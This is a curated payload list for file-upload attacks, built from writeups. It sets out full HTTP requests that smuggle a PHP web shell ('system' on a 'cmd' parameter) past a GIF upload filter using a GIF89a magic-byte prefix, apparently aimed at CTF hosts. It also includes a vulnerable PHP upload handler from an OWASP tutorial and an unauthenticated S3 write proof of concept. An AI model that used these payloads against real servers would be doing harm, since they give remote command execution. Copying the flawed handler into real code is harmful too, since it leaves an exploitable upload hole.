# Payloads — file-upload

_Verbatim payload / request patterns extracted from findings in this repo. Nothing invented._

## 1. Discourse: ImageMagick JPEG race + polyglot → arbitrary file read/RCE (CVE-2026-55420); also cache-poisoning XSS (CVE-2026-55674)
- Researcher: @kevin_mizu
- Post: https://x.com/kevin_mizu/status/2107783292091007306
- Sources: `posts/kevin_mizu/2026-10-07-2107783292091007306.md`

```
Polyglot payload + ImageMagick race (details in linked research article)
```

## 2. How I Hacked RemoteBinge’s GIF Upload Filter
- Source: `telegram writeups (verbatim excerpts)`

```
POST / HTTP/1.1
Host: ggvgxgtj.eu2.ctfio.com
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:137.0) Gecko/20100101 Firefox/137.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: es-ES,es;q=0.8,en-US;q=0.5,en;q=0.3
Accept-Encoding: gzip, deflate, br
Content-Type: multipart/form-data; boundary=----geckoformboundary8e30488b3243209b7b0caee76f7d108f
Content-Length: 375
Origin: https://ggvgxgtj.eu2.ctfio.com
Referer: https://ggvgxgtj.eu2.ctfio.com/
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Priority: u=0, i
Te: trailers
Connection: keep-alive
------geckoformboundary8e30488b3243209b7b0caee76f7d108f
Content-Disposition: form-data; name="email"
worm@worm.com
------geckoformboundary8e30488b3243209b7b0caee76f7d108f
Content-Disposition: form-data; name="badge_image"; filename="moon-15608_256.gif"
Content-Type: image/gif
GIF89aì��÷�����^  _  `abcdw e$#f('g*)g-+h0/i43j87kDBnIFoMKpQNqa^uÿ©vUÝ\ÝYÓcÝkÝsÜ{ÝMæFîLîDäTå\åTì\êDñIðdækåbèhèsä{ãW±ÿÍÊÝÚåâîëëèÿ÷_<:l   9**\a5lDwLLZ9¤7´HOH©6[¦g°fÊxÕÝßO¡ðêåùö¡6Hf:Ó!Mæ#kç6ö<ôàÝURrYVs]ZtJHo](UO0/g@>måq7g¥*XÇW¥èâÞTUYÁ½yüú£LYwEYuÉöô ,2=`KQZB\hÕ¢
ÖÒÏÊáÞñêYYY¿»xÅÁ|ñï ¬¨z´¯8ø25Z eebvifwmjx}Ïn;9fÒÍDHXòî%%%+++.:S 
------geckoformboundary8e30488b3243209b7b0caee76f7d108f--
```

## 3. How I Hacked RemoteBinge’s GIF Upload Filter
- Source: `telegram writeups (verbatim excerpts)`

```
POST / HTTP/1.1
Host: jmju9uah.eu2.ctfio.com
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:137.0) Gecko/20100101 Firefox/137.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: es-ES,es;q=0.8,en-US;q=0.5,en;q=0.3
Accept-Encoding: gzip, deflate, br
Content-Type: multipart/form-data; boundary=----geckoformboundary178c2c0e1271f1f65317e5845f33b815
Content-Length: 384
Origin: https://jmju9uah.eu2.ctfio.com
Referer: https://jmju9uah.eu2.ctfio.com/
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Priority: u=0, i
Te: trailers
Connection: keep-alive
------geckoformboundary178c2c0e1271f1f65317e5845f33b815
Content-Disposition: form-data; name="email"
worm@worm.com
------geckoformboundary178c2c0e1271f1f65317e5845f33b815
Content-Disposition: form-data; name="badge_image"; filename="shell.php"
Content-Type: image/gif
GIF89a
<?php system($_REQUEST['cmd']); ?>
------geckoformboundary178c2c0e1271f1f65317e5845f33b815--
```

## 4. How I Hacked RemoteBinge’s GIF Upload Filter
- Source: `telegram writeups (verbatim excerpts)`

```
GIF89a
<?php system($_GET['cmd']); ?>
```

## 5. Defending Against File Upload Vulnerabilities
- Source: `telegram writeups (verbatim excerpts)`

```
POST /images HTTP/1.1
Host: normal-website.com
Content-Length: 12345
Content-Type: multipart/form-data; boundary=---------------------------012345678901234567890123456---------------------------012345678901234567890123456
Content-Disposition: form-data; name="image"; filename="example.jpg"
Content-Type: image/jpeg
[...binary content of example.jpg...]
---------------------------012345678901234567890123456
Content-Disposition: form-data; name="description"This is an interesting description of my image.
---------------------------012345678901234567890123456
Content-Disposition: form-data; name="username"anonymous---------------------------012345678901234567890123456--
```

## 6. Unrestricted File Upload — OWASP (Bahasa Indonesia)
- Source: `telegram writeups (verbatim excerpts)`

```
<?php
if(isset($_POST['submit'])) {
  $target_dir = "uploads/";
  $target_file = $target_dir . basename($_FILES["fileToUpload"]["name"]);
  $uploadOk = 1;
  $imageFileType = strtolower(pathinfo($target_file,PATHINFO_EXTENSION));
  // Check if image file is a actual image or fake image
  if(isset($_POST["submit"])) {
    $check = getimagesize($_FILES["fileToUpload"]["tmp_name"]);
    if($check !== false) {
      echo "File is an image - " . $check["mime"] . ".";
      $uploadOk = 1;
    } else {
      echo "File is not an image.";
      $uploadOk = 0;
    }
  }
  // Check if file already exists
  if (file_exists($target_file)) {
    echo "Sorry, file already exists.";
    $uploadOk = 0;
  }
  // Check file size
  if ($_FILES["fileToUpload"]["size"] > 500000) {
    echo "Sorry, your file is too large.";
    $uploadOk = 0;
  }
  // Allow certain file formats
  if($imageFileType != "jpg" && $imageFileType != "png" && $imageFileType != "jpeg"
  && $imageFileType != "gif" ) {
    echo "Sorry, only JPG, JPEG, PNG & GIF files are allowed.";
    $uploadOk = 0;
  }
  // Check if $uploadOk is set to 0 by an error
  if ($uploadOk == 0) {
    echo "Sorry, your file was not uploaded.";
  // if everything is ok, try to upload file
  } else {
    if (move_uploaded_file($_FILES["fileToUpload"]["tmp_name"], $target_file)) {
      echo "The file ". basename( $_FILES["fileToUpload"]["name"]). " has been uploaded.";
    } else {
      echo "Sorry, there was an error uploading your file.";
    }
  }
}
?>
```

## 7. Unrestricted File Upload — OWASP (Bahasa Indonesia)
- Source: `telegram writeups (verbatim excerpts)`

```
<?php
if(isset($_POST['submit'])) {
  $target_dir = "uploads/";
  $target_file = $target_dir . basename($_FILES["fileToUpload"]["name"]);
  $uploadOk = 1;
  $imageFileType = strtolower(pathinfo($target_file,PATHINFO_EXTENSION));
  // Check if image file is a actual image or fake image
  $check = getimagesize($_FILES["fileToUpload"]["tmp_name"]);
  if($check === false) {
    echo "File is not an image.";
    $uploadOk = 0;
  }
  // Check file size
  if ($_FILES["fileToUpload"]["size"] > 500000) {
    echo "Sorry, your file is too large.";
    $uploadOk = 0;
  }
  // Allow certain file formats
  if($imageFileType != "jpg" && $imageFileType != "png" && $imageFileType != "jpeg"
  && $imageFileType != "gif" ) {
    echo "Sorry, only JPG, JPEG, PNG & GIF files are allowed.";
    $uploadOk = 0;
  }
  // Generate a random file name to prevent file overwrite
  $random_name = md5(uniqid(rand(), true)) . "." . $imageFileType;
  $target_file = $target_dir . $random_name;
  // Check if $uploadOk is set to 0 by an error
  if ($uploadOk == 0) {
    echo "Sorry, your file was not uploaded.";
  // if everything is ok, try to upload file
  } else {
    if (move_uploaded_file($_FILES["fileToUpload"]["tmp_name"], $target_file)) {
      echo "The file ". basename( $_FILES["fileToUpload"]["name"]). " has been uploaded.";
    } else {
      echo "Sorry, there was an error uploading your file.";
    }
  }
}
?>
```

## 8. The 403 That Wasn’t
- Source: `telegram writeups (verbatim excerpts)`

```
$ aws s3 cp poc_test.txt s3://redacted-oms-prod/poc_test.txt --no-sign-request
upload: ./poc_test.txt to s3://redacted-oms-prod/poc_test.txt
```
